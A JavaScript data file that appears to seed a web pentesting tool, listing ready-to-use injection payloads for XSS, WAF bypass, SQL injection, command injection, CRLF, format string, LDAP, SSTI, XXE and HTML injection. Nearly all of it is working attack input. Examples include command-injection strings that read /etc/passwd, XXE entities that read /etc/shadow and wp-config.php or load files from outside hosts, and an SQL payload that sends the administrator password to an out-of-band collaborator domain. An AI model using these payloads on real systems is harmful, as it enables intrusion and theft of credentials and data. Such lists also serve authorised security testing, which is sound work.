window.PAYLOAD_SEED_VERSION = 4;
window.PAYLOAD_SEED = [
 {
  "name": "XSS",
  "category": "XSS",
  "sections": [
   {
    "title": "Filter bypass",
    "payloads": [
     "Filter bypass-",
     "\"",
     ">",
     "<script>alertt(1)</script>",
     "<img src=x onerror=alert(1)>",
     "\"><script>alert('XSS')</script>",
     "\"><img src=x onerror=alert(1)>",
     "<svg onload=alert(1)>",
     "<iframe src=\"javascript:alert(1)\"></iframe>",
     "\"-alert(1)-\"",
     "';alert(1)//",
     "\\\";alert(1)//",
     "</script><script>alert(1)</script>",
     "<img/src='1'/onerror=alert(0)>",
     "<img src='1' onerror='alert(0)' <",
     "<sCrIpT>alert(1)</sCrIpT>",
     "<svg/onload=alert(1)>",
     "<img src=x onerror=alert`1`>",
     "setTimeout('ale'+'rt(2)');",
     "setInterval('ale'+'rt(10)');",
     "WAF bypass-",
     "<svg/onrandom=random onload=confirm(1)>",
     "<video onnull=null onmouseover=confirm(1)>",
     "?\"></script><base%20c%3D=href%3Dhttps:\\mysite>",
     "<a href=javas&#99;ript:alert(1)>",
     "\\u003e\\u003c\\u0068\\u0031 onclick=alert('1')\\u003e",
     "<script>alert(1)</script>",
     "<script>",
     "\"><script>",
     "<sCrIpT>alert(1)</script>",
     "setInterval('ale'+'rt(10)')"
    ]
   },
   {
    "title": "WAF Bypass",
    "payloads": [
     "<svg/onrandom=random onload=confirm(1)>",
     "<video onnull=null onmouseover=confirm(1)>",
     "?\"></script><base%20c%3D=href%3Dhttps:\\mysite>",
     "<a href=javas&#99;ript:alert(1)>",
     "\\u003e\\u003c\\u0068\\u0031 onclick=alert('1')\\u003e"
    ]
   }
  ]
 },
 {
  "name": "SQLI",
  "category": "SQLI",
  "sections": [
   {
    "title": "Filter bypass",
    "payloads": [
     "'",
     "''",
     "' OR '1'='1",
     "' OR '1'='1' -- -",
     "' OR 1=1--",
     "\" OR \"1\"=\"1",
     "admin' --",
     "' AND SLEEP(5)-- -",
     "' or 1=1 limit 1 --",
     "' AND SLEEP(5)--",
     "' WAITFOR DELAY '0:0:5'--",
     "'|| SELECT CASE WHEN SUBSTRING(PASSWORD,1,1)= THEN pg_sleep(10) ELSE '' END--",
     "\"SELECT * FROM admin WHERE pass = '\".md5(\"ffifdyop\", true).\"'\";",
     "' AND pg_sleep(5)--",
     "SLEEP(1) /*' or SLEEP(1) or '\" or SLEEP(1) or \"*/",
     "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
     "' AND (SELECT SUBSTRING(@@version,1,1))>'0'--",
     "' AND (SELECT SUBSTRING(version(),1,1))>'0'--",
     "' UNION SELECT 'abc','def' FROM dual--",
     "\"SELECT * FROM admin WHERE pass = ''or'6 ]  !r,  b '\";",
     "' ORDER BY 1##",
     "' UNION SELECT @@version, NULL--",
     "' UNION SELECT version(), NULL--",
     "' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_NSSZST'--",
     "' UNION SELECT table_name, NULL FROM information_schema.tables--",
     "' UNION SELECT NULL,username||':'||password FROM users--",
     "' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'--",
     "' UNION SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM \"http://'||(SELECT password FROM users WHERE username='administrator')||'s81561js9mzqunquj6qprvrndej57yvn.oastify.com\"> %remote;]>'),'/l') FROM dual--"
    ]
   },
   {
    "title": "Encoded",
    "payloads": [
     "%bf%27%20OR%201%3D1-- ",
     "%bf%27%20OR%201%3D1%23",
     "%bf%27%20UNION%20SELECT%201,@@version,3,4-- ",
     "%bf%27%20AND%20SLEEP(5)-- ",
     "%bf%27%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20@@version),0x7e))-- ",
     "%81%27%20OR%201%3D1-- ",
     "%82%27%20OR%201%3D1-- ",
     "%83%27%20OR%201%3D1-- ",
     "... (all 0x81-0xFE)",
     "%fe%27%20OR%201%3D1-- ",
     "%a1%27%20OR%201%3D1-- ",
     "%a2%27%20OR%201%3D1-- ",
     "... (0x81-0xFE)",
     "... (0x81-0x9F, 0xE0-0xFC)",
     "%bf%27%20OR%201%3D1--%20",
     "%bf%27%20OR%20%271%27%3D%271--%20",
     "%bf%27%20%29%20OR%201%3D1--%20",
     "%bf%27%20%27%29%20OR%201%3D1--%20",
     "%bf%27%20UNION%20SELECT%201%2C@@version%2C3%2C4--%20",
     "%bf%27%20UNION%20SELECT%20null%2Cusername%2Cpassword%2Cnull%20FROM%20users--%20",
     "%bf%27%20UNION%20SELECT%201%2Cuser%28%29%2C3%2C4--%20",
     "%bf%27%20UNION%20SELECT%201%2Cdatabase%28%29%2C3%2C4--%20",
     "%bf%27%20AND%20SLEEP%285%29--%20",
     "%bf%27%20AND%20IF%281%3D1%2CSLEEP%285%29%2C0%29--%20",
     "%bf%27%20AND%20EXTRACTVALUE%281%2CCONCAT%280x7e%2C%28SELECT%20@@version%29%2C0x7e%29%29--%20",
     "%bf%27%20AND%20UPDATEXML%281%2CCONCAT%280x7e%2C%28SELECT%20user%28%29%29%2C0x7e%29%2C1%29--%20",
     "%81%27%20OR%201%3D1--%20",
     "%81%27%20OR%201%3D1%23",
     "%81%27%20OR%20%271%27%3D%271--%20",
     "%81%27%20%29%20OR%201%3D1--%20",
     "%81%27%20%27%29%20OR%201%3D1--%20",
     "%81%27%20UNION%20SELECT%201%2C@@version%2C3%2C4--%20",
     "%81%27%20UNION%20SELECT%20null%2Cusername%2Cpassword%2Cnull%20FROM%20users--%20"
    ]
   },
   {
    "title": "Email",
    "payloads": [
     "http://example.com/item?id=1 AND 1=1 --",
     "http://example.com/item?id=1 AND 1=2 -- ",
     "http://example.com/item?id=1 AND IF(SUBSTRING(VERSION(), 1, 1) = '5', BENCHMARK(1000000, MD5(1)), 0) --"
    ]
   },
   {
    "title": "URL",
    "payloads": [
     "http://example.com/item?id=1 AND 1=1 --",
     "http://example.com/item?id=1 AND 1=2 -- ",
     "http://example.com/item?id=1 AND IF(SUBSTRING(VERSION(), 1, 1) = '5', BENCHMARK(1000000, MD5(1)), 0) --"
    ]
   }
  ]
 },
 {
  "name": "Command Injection",
  "category": "Command Injection",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     ";id",
     "|id",
     "||id",
     "&&id",
     "&id",
     "`id`",
     "$(id)",
     ";whoami",
     "|whoami",
     "||whoami",
     "&&whoami",
     "`whoami`",
     "$(whoami)",
     ";sleep 5",
     "|sleep 5",
     "||sleep 5",
     "&&sleep 5",
     "`sleep 5`",
     "$(sleep 5)",
     ";sleep${IFS}5",
     "|sleep${IFS}5",
     "&&sleep${IFS}5",
     "$(sleep${IFS}5)",
     ";cat /etc/passwd",
     "|cat /etc/passwd",
     "&&cat /etc/passwd",
     "$(cat /etc/passwd)",
     "`cat /etc/passwd`",
     ";cat${IFS}/etc/passwd",
     "{cat,/etc/passwd}",
     "cat</etc/passwd",
     ";ls${IFS}-la",
     "|ls${IFS}-la",
     "&&ls${IFS}-la",
     "%0Aid",
     "%0A/usr/bin/id",
     "%0Acat%20/etc/passwd",
     "a;id",
     "a|id",
     "a);id",
     "a)|id",
     "\";id;\"",
     "';id;'",
     "\"|id|\"",
     "'|id|'"
    ]
   }
  ]
 },
 {
  "name": "CRLF",
  "category": "CRLF",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "%%0a0aSet-Cookie:crlf=injection",
     "%0aSet-Cookie:crlf=injection",
     "%0d%0aSet-Cookie:crlf=injection",
     "%0dSet-Cookie:crlf=injection",
     "%23%0aSet-Cookie:crlf=injection",
     "%23%0d%0aSet-Cookie:crlf=injection",
     "%23%0dSet-Cookie:crlf=injection",
     "%25%30%61Set-Cookie:crlf=injection",
     "%25%30aSet-Cookie:crlf=injection",
     "%250aSet-Cookie:crlf=injection",
     "%25250aSet-Cookie:crlf=injection",
     "%2e%2e%2f%0d%0aSet-Cookie:crlf=injection",
     "%2f%2e%2e%0d%0aSet-Cookie:crlf=injection",
     "%2F..%0d%0aSet-Cookie:crlf=injection",
     "%3f%0d%0aSet-Cookie:crlf=injection",
     "%3f%0dSet-Cookie:crlf=injection",
     "%u000aSet-Cookie:crlf=injection"
    ]
   },
   {
    "title": "Parameter",
    "payloads": [
     "signin?next=",
     "?redirect=",
     "?returnUrl=",
     "?url=",
     "?q=test"
    ]
   }
  ]
 },
 {
  "name": "Format String",
  "category": "Format String",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "%s",
     "%x",
     "%X",
     "%d",
     "%i",
     "%u",
     "%c",
     "%f",
     "%p",
     "%n",
     "%s%s%s%s%s",
     "%x%x%x%x%x",
     "%d%d%d%d%d",
     "%p%p%p%p%p",
     "%n%n%n%n%n",
     "%10s",
     "%-10s",
     "%10d",
     "%08x",
     "%1$s",
     "%2$s",
     "%1$x",
     "%2$x",
     "%1$n",
     "{0}",
     "{1}",
     "{}",
     "{{7*7}}",
     "${7*7}",
     "%(name)s",
     "%(email)s",
     "%{name}",
     "%{email}",
     "%s@test.com",
     "%x@test.com",
     "%d@test.com",
     "%p@test.com",
     "%n@test.com",
     "test%s@test.com",
     "test%x@test.com"
    ]
   }
  ]
 },
 {
  "name": "LDAP",
  "category": "LDAP",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "*",
     "*)(&",
     "*))%00",
     "*()|%26'",
     "*()|&'",
     "*(|(mail=*))",
     "*(|(objectclass=*))",
     "*)(uid=*))(|(uid=*",
     "*/*",
     "*|",
     "/",
     "//",
     "//*",
     "@*",
     "|",
     "admin*",
     "admin*)((|userpassword=*)",
     "admin*)((|userPassword=*)",
     "x' or name()='username' or 'x'='y",
     "!",
     "%21",
     "%26",
     "%28",
     "%29",
     "%2A%28%7C%28mail%3D%2A%29%29",
     "%2A%28%7C%28objectclass%3D%2A%29%29",
     "%2A%7C",
     "%7C",
     "&",
     "(",
     ")",
     ")(cn=))\\x00"
    ]
   }
  ]
 },
 {
  "name": "SSTI",
  "category": "SSTI",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "{{7*7}}",
     "${7*7}",
     "#{7*7}",
     "<%= 7*7 %>",
     "*{7*7}",
     "7 * 7",
     "{{ ... }}",
     "${ ... }",
     "#{ ... }",
     "<%= ... %>",
     "{ ... }",
     "{{= ... }}",
     "{= ... }",
     "\\n= ... \\n",
     "*{ ... }",
     "@{ ... }",
     "@( ... )",
     "${{<%[%'\"}}%\\.",
     "(1/0).zxy.zxy"
    ]
   }
  ]
 },
 {
  "name": "XMLI",
  "category": "XMLI",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [ <!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>",
     "<!DOCTYPE foo [<!ENTITY xxe7eb97 SYSTEM \"file:///etc/passwd\"> ]>",
     "<!DOCTYPE foo [<!ENTITY xxe7eb97 SYSTEM \"file:///c:/boot.ini\"> ]>",
     "<!DOCTYPE foo [<!ENTITY xxe46471 SYSTEM \"http://crowdshield.com/.testing/rfi_vuln.txt\"> ]>",
     "<?xml version=\"1.0\"?><methodCall><methodName>demo.sayHello</methodName><params></params></methodCall>",
     "<?xml version=\"1.0\"?><change-log><text>Hello World</text></change-log>",
     "<?xml version=\"1.0\"?><change-log><text>&quot;Hello World&quot;</text></change-log>",
     "<?xml version=\"1.0\"?><!DOCTYPE change-log[ <!ENTITY myEntity \"World\"> ]><change-log><text>Hello &myEntity;</text></change-log>",
     "<?xml version=\"1.0\"?><!DOCTYPE change-log[ <!ENTITY myEntity \"World\"><!ENTITY myQuote \"&quot;\"> ]><change-log><text>&myQuote;Hello &myEntity;&myQuote;</text></change-log>",
     "<!ENTITY systemEntity SYSTEM \"robots.txt\">",
     "<change-log> <text>&systemEntity;</text> </change-log>",
     "<?xml version=\"1.0\"?> <!DOCTYPE change-log [ <!ENTITY systemEntity SYSTEM \"robots.txt\"> ]> <change-log> <text>&systemEntity;</text> </change-log>",
     "<?xml version=\"1.0\"?> <!DOCTYPE change-log [ <!ENTITY systemEntity SYSTEM \"../../../../boot.ini\"> ]> <change-log> <text>&systemEntity;</text> </change-log>",
     "<?xml version=\"1.0\"?> <!DOCTYPE change-log [ <!ENTITY systemEntity SYSTEM \"robots.txt\"> ]> <change-log> <text>&systemEntity;</text>; </change-log>",
     "<test> $lDOMDocument->textContent=<![CDATA[<]]>script<![CDATA[>]]>alert('XSS')<![CDATA[<]]>/script<![CDATA[>]]> </test>",
     "<?xml version=\"1.0\"?><change-log><text><script>alert(1)</script></text></change-log>",
     "count(/child::node())",
     "x' or name()='username' or 'x'='y",
     "<name>','')); phpinfo(); exit;/*</name>",
     "<![CDATA[<script>var n=0;while(true){n++;}</script>]]>",
     "<![CDATA[<]]>SCRIPT<![CDATA[>]]>alert('XSS');<![CDATA[<]]>/SCRIPT<![CDATA[>]]>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><foo><![CDATA[<]]>SCRIPT<![CDATA[>]]>alert('XSS');<![CDATA[<]]>/SCRIPT<![CDATA[>]]></foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><foo><![CDATA[' or 1=1 or ''=']]></foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file://c:/boot.ini\">]><foo>&xxe;</foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:////etc/passwd\">]><foo>&xxe;</foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:////etc/shadow\">]><foo>&xxe;</foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"https://crowdshield.com/.testing/rfi_vuln.txt\">]><foo>&xxe;</foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"http://xerosecurity.com/.testing/rfi_vuln.txt\">]><foo>&xxe;</foo>",
     "<xml ID=I><X><C><![CDATA[<IMG SRC=\"javas]]><![CDATA[cript:alert('XSS');\">]]>\"",
     "<xml ID=\"xss\"><I><B><IMG SRC=\"javas<!-- -->cript:alert('XSS')\"></B></I></xml><SPAN DATASRC=\"#xss\" DATAFLD=\"B\" DATAFORMATAS=\"HTML\"></SPAN></C></X></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>\"",
     "<xml SRC=\"https://crowdshield.com/.testing/rfi_vuln.txt\" ID=I></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>\"",
     "<HTML xmlns:xss><?import namespace=\"xss\" implementation=\"https://crowdshield.com/.testing/xss.html\"><xss:xss>XSS</xss:xss></HTML>",
     "<xml ID=I><X><C><![CDATA[<IMG SRC=\"javas]]><![CDATA[cript:alert('XSS');\">]]>",
     "<xml ID=\"xss\"><I><B>&lt;IMG SRC=\"javas<!-- -->cript:alert('XSS')\"&gt;</B></I></xml><SPAN DATASRC=\"#xss\" DATAFLD=\"B\" DATAFORMATAS=\"HTML\"></SPAN></C></X></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>",
     "<xml SRC=\"https://crowdshield.com/.testing/xss.html\" ID=I></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>",
     "<?xml version='1.0' standalone='no'?><!DOCTYPE foo [<!ENTITY % f5a30 SYSTEM \"https://crowdshield.com/.testing/rfi_vuln.txt\">%f5a30; ]>",
     "‘",
     "“",
     "<?xml version=\"1.0\"?> <!DOCTYPE change-log [ <!ENTITY systemEntity SYSTEM \"../../../boot.ini\" ]> <change-log> <text>&systemEntity;</text>; </change-log>",
     "<?xml version=\"1.0\" encoding=\"utf-8\"?><!DOCTYPE doc [<!ELEMENT test ANY ><!ENTITY xxe SYSTEM \"php://filter/read-convert.base64-encode/resource=file:///C:/boot.ini\" >]><doc><test>Contents of file: &xxe;</test></doc>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?> <!DOCTYPE foo [     <!ELEMENT foo ANY >  <!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]><foo>&xxe;</foo> ",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?> <!DOCTYPE foo [     <!ELEMENT foo ANY >   <!ENTITY xxe SYSTEM \"file:///etc/shadow\" >]><foo>&xxe;</foo>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?> <!DOCTYPE foo [     <!ELEMENT foo ANY >  <!ENTITY xxe SYSTEM \"file:///c:/boot.ini\" >]><foo>&xxe;</foo> ",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?> <!DOCTYPE foo [     <!ELEMENT foo ANY >   <!ENTITY xxe SYSTEM \"https://crowdshield.com/.testing/rfi.txt\" >]><foo>&xxe;</foo>",
     "\"}}</script><script>alert(1);</script></body></html><!-- ",
     "}}</script>'\"",
     "}}</script>'",
     "'}}</script>'",
     "'}}</script>\"",
     "<?xml version=\"1.0\" encoding=\"utf-16\" standalone=\"yes\"?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>https://wordpress.org/</string></value></param><param><value><string>http://xerosecurity.com</string></value></param></params></methodCall>",
     "<xml version=\"1.0\"?><!DOCTYPE XXE [<!ELEMENT methodName ANY ><!ENTITY xxe SYSTEM \"../../../../../../../etc/passwd\">]><methodCall><methodName>&xxe</methodName></methodCall>",
     "<xml version=\"1.0\"?><!DOCTYPE XXE [<!ELEMENT methodName ANY ><!ENTITY xxe SYSTEM \"http://xerosecurity.com/.testing/rfi_vuln.txt\">]><methodCall><methodName>&xxe</methodName></methodCall>",
     "<xml version=\"1.0\"?><!DOCTYPE XXE [<!ELEMENT methodName ANY ><!ENTITY xxe SYSTEM \"https://crowdshield.com/.testing/rfi_vuln.txt\">]><methodCall><methodName>&xxe</methodName></methodCall>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:////dev/random\">]><foo>&xxe;</foo>",
     "<xml ID=\"xss\"><I><B><IMG SRC=\"javas<!-- -->cript:alert('XSS')\"></B></I></xml><SPAN DATASRC=\"#xss\" DATAFLD=\"B\" DATAFORMATAS=\"HTML\"></SPAN></C></X></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>",
     "<xml SRC=\"xsstest.xml\" ID=I></xml><SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>",
     "<HTML xmlns:xss><?import namespace=\"xss\" implementation=\"http://ha.ckers.org/xss.htc\"><xss:xss>XSS</xss:xss></HTML>",
     "<?xml version=\"1.0\" encoding=\"utf-8\"?><!DOCTYPE doc [<!ELEMENT test ANY ><!ENTITY xxe SYSTEM \"php://filter/read-convert.base64-encode/resource=file:///C:/htdocs/wordpress/wp-config.php\" >]><doc><test>Contents of file: &xxe;</test></doc>",
     "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]><foo>&xxe;</foo><?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/shadow\">]><foo>&xxe;</foo>",
     " <?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///c:/boot.ini\" >]><foo>&xxe;</foo> <?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY >   <!ENTITY xxe SYSTEM \"http://www.attacker.com/text.txt\">]><foo>&xxe;</foo>",
     "}}</script><script>alert(1);</script></body></html><!-- ",
     "\"}}</script>'",
     "}}</script>\"\"'\"",
     "<?xml version=\"1.0\" standalone=\"yes\"?><!DOCTYPE ernw [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\" > ]><svg width=\"500px\" height=\"40px\" xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" version=\"1.1\">&xxe;</svg>",
     "<?xml version=\"1.0\" standalone=\"yes\"?><!DOCTYPE ernw [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\" > ]><svg width=\"500px\" height=\"100px\" xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" version=\"1.1\"><text font-family=\"Verdana\" font-size=\"16\" x=\"10\" y=\"40\">&xxe;</text></svg>",
     "<![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>"
    ]
   }
  ]
 },
 {
  "name": "HTML",
  "category": "HTML",
  "sections": [
   {
    "title": "Payloads",
    "payloads": [
     "<i>HTML-TEST</i>",
     "<strong>HTML-TEST</strong>",
     "<u>HTML-TEST</u>",
     "<mark>HTML-TEST</mark>",
     "<s>HTML-TEST</s>",
     "<font color=\"red\">HTML-TEST</font>",
     "<h2>HTML-TEST</h2>",
     "<a href=\"https://example.com\">CLICK-HTML-TEST</a>",
     "<img src=\"https://example.com/test.png\">",
     "<iframe src=\"https://example.com\"></iframe>",
     "<B>HTML-TEST</B>",
     "<b >HTML-TEST</b>",
     "<div style=\"color:red\">HTML-TEST</div>",
     "<span style=\"font-size:40px\">HTML-TEST</span>",
     "<marquee>HTML-TEST</marquee>",
     "\"><b>HTML-TEST</b>",
     "'><b>HTML-TEST</b>"
    ]
   }
  ]
 }
];
